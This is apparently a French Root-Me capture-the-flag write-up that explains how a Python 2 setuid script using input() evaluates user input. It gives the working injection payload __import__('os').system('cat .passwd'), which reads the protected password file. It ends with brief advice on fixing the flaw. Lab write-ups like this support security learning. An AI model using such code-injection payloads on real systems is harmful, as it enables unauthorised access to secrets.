# \[Root-Me\] App \- Script — Python \- input()

---

## 1\. Reconnnaissance

```py
    #!/usr/bin/python2
     
    import sys
     
    def youLose():
        print "Try again ;-)"
        sys.exit(1)
     
     
    try:
        p = input("Please enter password : ")
    except:
        youLose()
     
     
    with open(".passwd") as f:
        passwd = f.readline().strip()
        try:
            if (p == int(passwd)):
                print "Well done ! You can validate with this password !"
        except:
            youLose()
```

Point clé :

- On est en Python 2\.  
- Dans cette version input évalue l’entrée comme du code un peu comme eval(raw\_input()).&nbsp;

---

## 2\. Exploitation

```sh
app-script-ch6@challenge02:~$ ./setuid-wrapper
Please enter password : __import__('os').system('cat .passwd')
********************
```

&nbsp;

Explication :

- Le code éxécute cat .passwd et l’affiche sur le terminal, simplement.

---

## 3\. Solution

Utiliser python3 aurait évité ce problème, mais sinon filtrer l’entrée utilisateur est tout aussi protecteur.

---

